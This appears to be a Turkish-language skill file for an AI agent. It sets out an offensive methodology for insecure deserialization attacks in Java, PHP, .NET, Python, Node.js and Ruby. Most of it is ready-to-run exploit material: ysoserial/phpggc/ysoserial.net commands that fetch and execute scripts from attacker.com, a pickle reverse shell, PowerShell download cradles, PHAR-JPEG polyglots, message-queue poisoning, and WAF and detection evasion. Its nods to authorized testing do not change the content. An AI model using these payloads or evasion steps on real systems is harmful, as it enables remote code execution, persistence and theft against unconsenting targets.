---
name: offensive-deserialization
description: "Java, PHP, .NET, Python, Node.js ve Ruby'de güvenli olmayan deserialization sömürüsü. ysoserial/phpggc/ysoserial.net ile gadget zinciri kurulumu, ObjectInputStream ve BinaryFormatter sink tespiti, pickle __reduce__ RCE'si, phar:// wrapper suistimali, Jackson polimorfik tiplendirme, Json.NET TypeNameHandling, ViewState kurcalama, node-serialize IIFE enjeksiyonu, Ruby Marshal.load ve YAML.load gadget'ları, Spring/Hibernate/Laravel/Symfony için framework'e özgü zincirler, Kubernetes admission webhook'ları ve mesaj kuyruğu tüketicileri dahil modern saldırı yüzeyleri, kodlama katmanları ve content-type manipülasyonu ile WAF atlatma, ve serialVersionUID/JMX/RMI vektörleri. Penetrasyon testinde deserialization sink'leri, cookie'lerde veya istek gövdelerinde serileştirilmiş veri, gadget zinciri geliştirme, magic method suistimali, ysoserial payload üretimi ya da hedef uygulamalarda marshalling/unmarshalling mantığının herhangi bir incelemesi söz konusuysa kullan."
---

# Deserialization (Güvenli Olmayan Serileştirme) -- Saldırı Metodolojisi

Deserialization açıkları, uygulama serileştirilmiş bayt akışlarından verinin tipini,
bütünlüğünü veya kaynağını doğrulamadan nesne yeniden kurduğunda doğar. Nesnenin
yeniden kurulması kurucuları, finalizer'ları ve dile özgü magic methodları tetikler;
bu yüzden serileştirilmiş girdiyi kontrol eden bir saldırgan, uygulama seviyesindeki
herhangi bir doğrulama çalıştırılmadan uzaktan kod yürütmeye ulaşır.

## Hızlı İş Akışı
1. Opak herhangi bir binary veya kodlanmış veriyi kabul eden her giriş noktasını sayımlayın -- cookie'ler,
   HTTP gövdeleri, header'lar, mesaj kuyruğu mesajları, dosya yüklemeleri, GraphQL custom scalar'ları,
   gRPC alanları, JMX/RMI endpoint'leri.
2. Serileştirme formatının parmak izini magic baytlar, content-type header'ları ve
   hata davranışıyla çıkarın (bkz. Tanıma İmzaları).
3. Hata sayfalarından, HTTP header'larından veya kaynak koddan sunucu tarafı dili ve
   framework sürümünü belirleyin.
4. Hedef classpath'ine veya kurulu paketlere uyan aday gadget zincirlerini seçin.
   Yükleri ysoserial, phpggc, ysoserial.net veya elle kurulumla üretin.
5. Tespit ettiğiniz giriş noktasından teslim edin. Yıkıcı yan etkiler olmadan yürütmeyi
   doğrulamak için sadece DNS'e dayalı ya da sleep tabanlı kanıtla başlayın.
6. Kanıttan (proof-of-concept) penetrasyon testinin hedefine izinler dahilinde yükseltin (escalate).
7. Zincirin tamamını belgeler: giriş noktası, format, gadget zinciri, kütüphane sürümleri, kanıt.

---
## Tanıma İmzaları

| Format | İmza | Notlar |
|---|---|---|
| Java ObjectInputStream | Hex `ac ed 00 05`, Base64 `rO0AB` | Cookie'ler, POST gövdeleri, JMX/RMI akışları |
| PHP serialize | `O:<len>:"ClassName":` veya `a:<count>:{` | Cookie'lerde sık sık Base64'e sarılır |
| .NET BinaryFormatter | Base64 `AAEAAAD/////` | ViewState, remoting, session state |
| Python pickle | Opcode `\x80\x04\x95` (v4+), daha eskide `(dp0` metni | Redis cache'leri, Celery görevleri, ML hatları |
| Ruby Marshal | `\x04\x08` baş baytları | Eski Rails uygulamalarında session cookie'leri |
| YAML (herhangi bir dil) | `--- !ruby/object:` veya `!!python/object/apply:` | Tag tabanlı nesne oluşturma |
| Java XMLDecoder | `<java>` veya `<object class=` içeren `<?xml` | Eski Java yönetim panelleri |
| .NET Json.NET | JSON'da `"$type":` anahtarı | TypeNameHandling != None |
| Java Jackson | `["class.name", {` JSON dizi sarmalayıcısı | enableDefaultTyping / polimorfik işleme |

---
## Java Deserialization

`ObjectInputStream.readObject()` classpath üzerindeki keyfi sınıfları örnekler.
Yıllara yayılmış kütüphane kodu kullanılabilir gadget zincirleri sağlar.

### Sink Tespiti

```java
// Direct ObjectInputStream usage
ObjectInputStream ois = new ObjectInputStream(inputStream);
Object obj = ois.readObject();

// XMLDecoder -- equally dangerous, often overlooked
XMLDecoder decoder = new XMLDecoder(inputStream);
Object obj = decoder.readObject();

// XStream without allowlist
XStream xstream = new XStream();
Object obj = xstream.fromXML(userInput);

// Jackson polymorphic typing -- CVE-2017-7525 and successors
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping();

// Jackson @JsonTypeInfo on base class
@JsonTypeInfo(use = JsonTypeInfo.Id.CLASS)
public abstract class BaseCommand { }

// JMX/RMI endpoints -- default port 1099, often unauthenticated
```

### serialVersionUID ve Classpath Kısıtları

Her serileştirilebilir Java sınıfı bir `serialVersionUID` taşır. Uyuşmazlık, gadget
mantığı çalışmadan `InvalidClassException` üretir. Sunucunun UID'sini hata mesajlarından
veya decompile edilmiş JAR'lardan çıkarın, sonra payload'ı ysoserial'in kaynak sürümüyle
yeniden derleyin. UID genellikle sadece büyük sürüm (major release) geçişlerinde
değişir; tam sürüm bilinmeyense yaygın sürümleri brute-force etmek yapılabilir.

### ysoserial Gadget Zincirleri

Zinciri hedef classpath'inde bulunan kütüphanelerle eşleştirin.

```bash
# CommonsCollections -- most widely applicable
# CC1: commons-collections 3.1, JDK < 8u72
java -jar ysoserial.jar CommonsCollections1 'curl http://attacker.com/cb' > payload.bin
# CC5: later JDK versions where CC1 is patched
java -jar ysoserial.jar CommonsCollections5 'curl http://attacker.com/cb' > payload.bin
# CC7: Hashtable entry point, bypasses some ObjectInputFilter rules
java -jar ysoserial.jar CommonsCollections7 'id > /tmp/proof.txt' > payload.bin

# Spring chain -- requires spring-core + spring-beans
java -jar ysoserial.jar Spring1 'wget http://attacker.com/s.sh -O /tmp/s.sh' > payload.bin
# Hibernate chain -- requires hibernate-core
java -jar ysoserial.jar Hibernate1 'bash -c {echo,BASE64}|{base64,-d}|bash' > payload.bin
# CommonsBeanutils -- present in many apps via shaded dependencies
java -jar ysoserial.jar CommonsBeanutils1 'ping -c 3 attacker.com' > payload.bin

# URLDNS -- DNS lookup only, no RCE, safe for detection confirmation
java -jar ysoserial.jar URLDNS 'http://deser-confirm.attacker.com' > payload.bin

# JRMPClient -- redirect deser to attacker-controlled JRMP listener
java -jar ysoserial.jar JRMPClient 'attacker.com:1099' > payload.bin
# On attacker host, serve secondary payload via JRMP listener
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 1099 CommonsCollections5 'id'
```

### JMX/RMI Deserialization

JMX ve RMI registry'leri makina üzerinden serileştirilmiş nesne kabul eder ve iç
ağlarda sık sık kimlik doğrulamasız dışa açık olur.

```bash
# Scan for RMI registries
nmap -sV -p 1099,1098,9010,9011 --script rmi-dumpregistry TARGET

# marshalsec: exploit RMI/JNDI
java -cp marshalsec-0.0.3-SNAPSHOT-all.jar marshalsec.jndi.RMIRefServer \
  "http://attacker.com:8080/#ExploitClass" 1099
```

### Jackson Polimorfik Tiplendirme

`enableDefaultTyping()` veya `@JsonTypeInfo(use = Id.CLASS)` aktifken, oluşturulacak
sınıfın adını taşıyan bir JSON dizisi sunarsınız.

```json
["com.sun.rowset.JdbcRowSetImpl",
 {"dataSourceName":"ldap://attacker.com:1389/Exploit","autoCommit":true}]
```

Jackson geliştiricileri denylist'e sürekli sınıf ekler. Hedefin sürümünü bilinen
bypass sınıflarına göre kontrol edin: `org.apache.ibatis.datasource.jndi.JndiDataSourceFactory`,
`com.caucho.config.types.ResourceRef` ve ona benzer JNDI kabiliyetli bean'ler.

---
## PHP Deserialization

`unserialize()` nesneleri örnekler ve yeniden kurulum sırasında magic methodları
(`__wakeup`, `__destruct`, `__toString`) çağırır. `phar://` stream wrapper'ı açık bir
`unserialize()` çağrısı olmadan deserialization tetikler.

### Sink Tespiti

```php
// Direct unserialize
$obj = unserialize($userInput);

// phar:// wrapper -- any file operation on a phar:// path is a sink
file_exists("phar://uploads/avatar.jpg");
is_dir("phar://" . $userControlledPath);
// Triggering functions: file_exists, is_dir, is_file, file_get_contents,
// fopen, fileatime, filectime, filemtime, filesize, copy, rename, unlink,
// stat, lstat, getimagesize, exif_read_data, hash_file, md5_file, sha1_file
```

### phpggc Gadget Zincirleri

```bash
phpggc -l  # List all available chains

# Laravel RCE -- PendingBroadcast + Dispatcher, works 5.5 through 9.x
phpggc Laravel/RCE1 system 'id' -b        # -b = base64
phpggc Laravel/RCE10 system 'cat /etc/passwd' -s  # -s = serialized

# Symfony RCE -- targets process component
phpggc Symfony/RCE4 exec 'curl http://attacker.com/s.sh|bash' -b
# Monolog RCE -- present in most Composer projects
phpggc Monolog/RCE1 system 'whoami' -b
# Guzzle / WordPress chains
phpggc Guzzle/RCE1 system 'id' -b
phpggc WordPress/RCE1 system 'id' -b

# PHAR output instead of raw serialized data
phpggc Laravel/RCE1 system 'id' -p phar -o exploit.phar
# PHAR polyglot disguised as JPEG
phpggc Laravel/RCE1 system 'id' -p phar -pp header.jpg -o exploit.jpg
```

### phar:// Sömürüsü

phar:// wrapper'ı PHAR arşivinin metadata bölümünü her dosya işleminde deserializes
eder. Sink bir dosya fonksiyonudur, `unserialize()` değil; bu yüzden birçok denetimden
kaçar.

```php
// Build a malicious PHAR (php.ini: phar.readonly = 0)
$phar = new Phar('exploit.phar');
$phar->startBuffering();
$phar->addFromString('test.txt', 'test');
$object = new VulnerableClass();
$object->command = 'id';
$phar->setMetadata($object);
$phar->stopBuffering();

// Create a polyglot by prepending a JPEG header
$jpegHeader = file_get_contents('legitimate.jpg');
file_put_contents('exploit.jpg', $jpegHeader . file_get_contents('exploit.phar'));
```

Polyglot'u görüntü olarak yükleyin, sonra `phar://uploads/exploit.jpg/test.txt`
yoluna referans veren bir dosya işlemi tetikleyin.

---
## .NET Deserialization

`BinaryFormatter` en tehlikeli .NET serializatörüdür. Microsoft onu resmi olarak
kullanımdan kaldırdı (deprecated), ama eski uygulamalar ve iç araçlar hâlâ kullanır.

### Sink Tespiti

```csharp
// BinaryFormatter -- deprecated, always dangerous
BinaryFormatter formatter = new BinaryFormatter();
object obj = formatter.Deserialize(stream);

// SoapFormatter / NetDataContractSerializer -- equally dangerous, less common

// LosFormatter -- used in ViewState
LosFormatter los = new LosFormatter();
object obj = los.Deserialize(viewStateString);

// Json.NET with TypeNameHandling != None
JsonConvert.DeserializeObject<object>(json, new JsonSerializerSettings {
    TypeNameHandling = TypeNameHandling.All  // or Objects, Arrays, Auto
});
```

### ysoserial.net Payload'ları

```powershell
# TypeConfuseDelegate -- broad .NET coverage
ysoserial.exe -g TypeConfuseDelegate -f BinaryFormatter -c "ping attacker.com"
# WindowsIdentity -- when TypeConfuseDelegate is blocked
ysoserial.exe -g WindowsIdentity -f BinaryFormatter -c "certutil -urlcache -split -f http://attacker.com/s.exe C:\Temp\s.exe"
# TextFormattingRunProperties -- targets WPF/XAML
ysoserial.exe -g TextFormattingRunProperties -f BinaryFormatter -c "calc.exe"
# PSObject -- PowerShell-specific
ysoserial.exe -g PSObject -f BinaryFormatter -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.com/ps.ps1')"
# Json.NET TypeNameHandling
ysoserial.exe -g ObjectDataProvider -f Json.Net -c "cmd /c whoami > C:\proof.txt"
# Base64 output for ViewState or cookie injection
ysoserial.exe -g TypeConfuseDelegate -f LosFormatter -c "ping attacker.com" -o base64
```

### ViewState Sömürüsü

ASP.NET ViewState serileştirilmiş gizli form alanıdır. MAC doğrulaması kapalıysa
veya machine key biliniyorsa gadget zincirini doğrudan enjekte edersiniz.

```bash
# If machine key is known (web.config disclosure, default keys):
ysoserial.exe -p ViewState \
  -g TextFormattingRunProperties \
  -c "powershell -enc BASE64CMD" \
  --validationalg="SHA1" \
  --validationkey="KNOWN_KEY" \
  --generator="GENERATOR_VALUE" \
  --path="/target/page.aspx" \
  --islegacy
```

### Json.NET TypeNameHandling

`TypeNameHandling` `None` olmadığında `$type` özelliği oluşturmayı yönetir.

```json
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c whoami"]
  },
  "ObjectInstance": {"$type": "System.Diagnostics.Process, System"}
}
```

---
## Python Deserialization

Python'un `pickle`'ı deserialization sırasında `__reduce__` methodu üzerinden keyfi
kod çalıştırır. Güvenilmeyen pickle verisini deserialize etmenin güvenli bir yolu yoktur.

### pickle RCE

```python
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

payload = pickle.dumps(Exploit())
print(base64.b64encode(payload).decode())

# Reverse shell variant
class ReverseShell:
    def __reduce__(self):
        return (os.system, (
            'python3 -c \'import socket,subprocess,os;'
            's=socket.socket();s.connect(("attacker.com",4444));'
            'os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);'
            'os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])\'',))

# Chained multi-step payload
class ChainedExploit:
    def __reduce__(self):
        return (eval, ("__import__('os').system('wget http://attacker.com/i -O /tmp/i && chmod +x /tmp/i && /tmp/i')",))
```

### yaml.load RCE

`yaml.load()` güvenli loader olmadan keyfi nesne oluşturmaya izin verir.

```yaml
# Direct command execution
!!python/object/apply:os.system
- "curl http://attacker.com/callback"

# Subprocess with output
!!python/object/apply:subprocess.check_output
- ["id"]
```

```bash
# Find unsafe yaml.load in codebase
grep -rn "yaml\.load\s*(" --include="*.py" /path/to/codebase
```

### Diğer Python Vektörleri

```python
import shelve   # Uses pickle internally -- RCE on shelve.open() of attacker-controlled .db
import marshal  # Code object injection via marshal.loads()
import jsonpickle  # Third-party, same risks as pickle via jsonpickle.decode()
```

---
## Node.js Deserialization

### node-serialize IIFE Deseni

`node-serialize` kütüphanesi serileştirilmiş fonksiyonları `_$$ND_FUNC$$_` ile işaretler.
Sona `()` eklemek, deserialization sırasında çalıştırılan bir IIFE oluşturur.

```javascript
// Trailing () causes immediate execution
{"role":"_$$ND_FUNC$$_function(){require('child_process').execSync('curl http://attacker.com/cb')}()"}

// Base64-wrapped to avoid character issues
{"p":"_$$ND_FUNC$$_function(){eval(Buffer.from('BASE64PAYLOAD','base64').toString())}()"}
```

### funcster

```javascript
// funcster deserializes via new Function() constructor
{"__js_function": "function(){return require('child_process').execSync('id').toString()}"}
```

Cookie'lerde, session tokenlarında ve istek gövdelerinde `_$$ND_FUNC$$_` ve
`__js_function` arayın.

---
## Ruby Deserialization

`Marshal.load` ve `YAML.load` ikisi de keyfi nesne örnekler ve Rails uygulamalarında
yaygın sink'lerdir.

### Marshal.load Gadget'ları

```ruby
# Gem::Requirement chain (Ruby 2.x) / Gem::Installer (varies by version)
# ERB template execution chain
require 'erb'
class Exploit
  def initialize
    @template = "<%= `id` %>"
  end
end
payload = Marshal.dump(exploit_chain)
encoded = Base64.strict_encode64(payload)
```

### YAML.load Gadget'ları

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
       read: 0
       header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
       socket: &1 !ruby/object:Gem::RequestSet
           sets: !ruby/object:Net::WriteAdapter
               socket: !ruby/module 'Kernel'
               method_id: :system
           git_set: "curl http://attacker.com/callback"
       method_id: :resolve
```

5.2 öncesi Rails session cookie'leri imzalı ama şifresiz Marshal verisi kullanırdı.
`secret_key_base` değerine sahipseniz gadget zinciri içeren session cookie'leri
üretirsiniz (forge).

---
## Modern Saldırı Vektörleri

### Kubernetes Admission Webhook'ları

Admission controller'lar `AdmissionReview` JSON'unu deserialize eder. Bir webhook,
admission isteğinden annotation veya label değerlerini güvensiz bir deserializatöre
geçiyorsa küme seviyesinde bir RCE vektörü yaratır.

```yaml
apiVersion: v1
kind: Pod
metadata:
  name: test-pod
  annotations:
    config-data: "rO0ABXNyABFqYXZhLnV0aWwuSGFzaE1hcAUH..."
spec:
  containers:
  - name: test
    image: nginx
```

Payload, genellikle yükseltilmiş küme izinlerine sahip olan webhook'un bağlamında çalışır.

### Mesaj Kuyruğu Tüketicileri

Kafka, RabbitMQ, SQS veya Redis'ten tüketen uygulamalar mesaj payload'larını sıklıkla
körlemesine deserialize eder. Producer erişimiyle her tüketiciyi zehir edersiniz.

```python
import redis, pickle, os

class Exploit:
    def __reduce__(self):
        return (os.system, ('curl http://attacker.com/callback',))

r = redis.Redis(host='target-redis', port=6379)
r.lpush('celery', pickle.dumps({
    'body': pickle.dumps(Exploit()),
    'content-type': 'application/x-python-serialize',
}))
```

### Serverless Tetikleyicileri

S3, SNS veya SQS'ten event payload'larını deserialize eden serverless fonksiyonlar,
event kaynağı saldırgan kontrolünde sayılabilirse (örn. herkese açık yükleme)
kırılgandır.

```python
def handler(event, context):
    obj = s3.get_object(Bucket=event['Records'][0]['s3']['bucket']['name'],
                        Key=event['Records'][0]['s3']['object']['key'])
    data = pickle.loads(obj['Body'].read())  # RCE if attacker uploads to bucket
```

---
## Kaçış Teknikleri

### WAF ve Filtre Atlatma

```bash
# Double Base64 -- changes byte pattern
cat payload.bin | base64 | base64 > double_encoded.txt

# Gzip before Base64 -- entirely different pattern
gzip -c payload.bin | base64 > compressed_payload.txt

# URL encoding
cat payload.bin | python3 -c "import sys,urllib.parse; print(urllib.parse.quote(sys.stdin.buffer.read()))"

# Unicode escaping for JSON payloads -- replace ASCII in $type with \uXXXX
# Parameter splitting -- some apps concatenate params before deserializing
```

### Content-Type Manipülasyonu

Formata özgü WAF kurallarını atlatmak için teslim formatını değiştirin:

```http
POST /api/endpoint HTTP/1.1
Content-Type: application/x-java-serialized-object

[binary payload]
```

```xml
<?xml version="1.0"?>
<java class="java.beans.XMLDecoder">
  <object class="java.lang.Runtime" method="getRuntime">
    <void method="exec">
      <string>curl http://attacker.com/callback</string>
    </void>
  </object>
</java>
```

### Kodlama Katmanları

Birçok uygulama birden çok kodlama katmanı uygular. Payload'ınızı buna uygun sırada sarın:

1. Gadget zincirini serileştirin.
2. Bilinen veya sızdırılmış anahtarla şifreleyin (session cookie'leri, ViewState machine key'leri).
3. Bütünlük kontrolü varsa HMAC uygulayın (imza anahtarını gerektirir).
4. Base64 kodlayın, sorgu parametresiyle gönderiliyorsa URL kodlayın.

Anahtarınız yoksa framework dokümantasyonundaki varsayılan anahtarları, path traversal
veya SSRF ile açığa çıkan key ifşalarını veya anahtarsız şifreleme için padding oracle
saldırılarını arayın.

---
## Tespit / Savunacı Perspektifi

Savunmacı tespiti anlamak, uyarı tetiklemeyen payload üretmeye yarar.

**Savunacıların eşleştirdiği ağ imzaları:**
- HTTP trafiğinde Java magic baytları `ac ed 00 05` / Base64 `rO0AB`
- Form alanlarında veya cookie'lerde .NET `AAEAAAD/////`
- İstek parametrelerinde PHP `O:\d+:" `
- JSON gövdelerde `$type` anahtarları (Json.NET)
- Node.js cookie'lerinde `_$$ND_FUNC$$_`
- YAML girdilerinde `!!python/object` tag'leri

**Karşılaşacağınız çalışma zamanı savunmaları:**
- Java `ObjectInputFilter` (JEP 290) -- sınıf allowlist/denylist. Atlatma: filtrenin
  izin verdiği setin içinde kaldığı sürece çalışmayı sağlayan zincirler.
- .NET `SerializationBinder` -- tip çözümlemesini kısıtlar. Atlatma: izinli
  namespace içinde kalıp yine de yürütmeyi sağlayan tipler.
- `unserialize()` içinde PHP `allowed_classes` -- oluşturmayı sınırlar. Atlatma: yalnızca
  izinli sınıfları kullanarak veya parametrenin uygulanmadığı phar:// üzerinden sink'e ulaşarak.
- Serileştirilmiş desenler üzerine WAF kuralları -- kodlama, sıkıştırma veya
  content-type değişimiyle atlatılır.
- RASP -- deserialization çağrılarını enstrümante eder. Kapsamını ölçmek için önce
  URLDNS veya sleep payload'larıyla test edin.

**Saldırınızın ürettiği log izleri:**
- Sunucu loglarında `ClassNotFoundException` / `ClassCastException` (başarısız zincir)
- `ObjectInputStream`, `readObject`, `readResolve` referans veren stack trace'ler
- Uygulama sunucusundan olağandışı dış DNS/HTTP
- JVM/yorumlayıcı sürecinden yeni süreç başlatma

---
## Penetrasyon Testi Kopya Kâğıdı

| Senaryo | Araç | Payload | Doğrulama |
|---|---|---|---|
| Java, Commons Collections 3.x | ysoserial | `CommonsCollections1`-`7` | Önce URLDNS |
| Java, bilinmeyen classpath | ysoserial | `URLDNS` sonra hata tabanlı numaralandırma | DNS callback |
| PHP Laravel 5.x-9.x | phpggc | `Laravel/RCE1`-`RCE10` | DNS veya sleep |
| PHP dosya yükleme + dosya işlemi | phpggc | `-p phar -pp header.jpg` polyglot | phar:// tetikleme |
| .NET BinaryFormatter | ysoserial.net | `TypeConfuseDelegate` | Süreç veya DNS |
| .NET ViewState, bilinen anahtar | ysoserial.net | Anahtar parametreli `-p ViewState` | Blind exec |
| .NET Json.NET TypeNameHandling | ysoserial.net | `ObjectDataProvider` `-f Json.Net` | Dosya yazma veya OOB |
| Web uygulamasında Python pickle | Elle | `__reduce__` + `os.system` | Curl callback |
| Python Celery/Redis | Elle | Görev kuyruğuna pickle | Tüm tüketiciler çalıştırır |
| Python yaml.load | Elle | `!!python/object/apply:os.system` | OOB callback |
| Node.js node-serialize | Elle | `_$$ND_FUNC$$_function(){...}()` | Reverse shell |
| Rails cookie'sinde Ruby Marshal | Elle | Gem::Requirement + secret_key_base | Session forge + RCE |
| K8s admission webhook | ysoserial/elle | Pod annotation içinde payload | Webhook callback |

**Güvenli doğrulama sırası (her zaman buradan başlayın):**
1. Deserialization gerçekleştiğini doğrulamak için URLDNS (Java) veya DNS-callback komutu gönderin.
2. Ağ çıkışına gerek duymadan kod yürütmeyi doğrulamak için sleep/delay payload'ı gönderin.
3. Penetrasyon testi için yetkilendirilmiş hedefe yükseltin.

---
## Temel Kaynaklar

**Araçlar:**
- ysoserial (Java): https://github.com/frohoff/ysoserial
- phpggc (PHP): https://github.com/ambionics/phpggc
- ysoserial.net (.NET): https://github.com/pwntester/ysoserial.net
- marshalsec (Java JNDI/RMI): https://github.com/mbechler/marshalsec
- GadgetInspector: https://github.com/JackOfMostTrades/gadgetinspector
- Burp Deserialization Scanner (BApp Store)

**Kritik CVE'ler:**
CVE-2015-4852 (WebLogic T3), CVE-2017-7525 (Jackson defaultTyping),
CVE-2017-9805 (Struts 2 XStream), CVE-2018-1000861 (Jenkins Stapler),
CVE-2019-2725 (WebLogic XMLDecoder), CVE-2019-6340 (Drupal REST),
CVE-2019-18935 (Telerik UI .NET), CVE-2020-9484 (Tomcat session persistence),
CVE-2020-36188 (Jackson SSRF via JNDI), CVE-2021-21978 (VMware View Planner),
CVE-2023-34362 (MOVEit Transfer), CVE-2023-46604 (ActiveMQ RCE)

**Araştırma:**
"Marshalling Pickles" (Frohoff/Lawrence, AppSecCali 2015), "Friday the 13th: JSON
Attacks" (Munoz/Mirosh, BlackHat 2017), "Are You My Type?" (Munoz/Mirosh, .NET
serializatörleri), OWASP Deserialization Cheat Sheet, PortSwigger Insecure Deserialization.
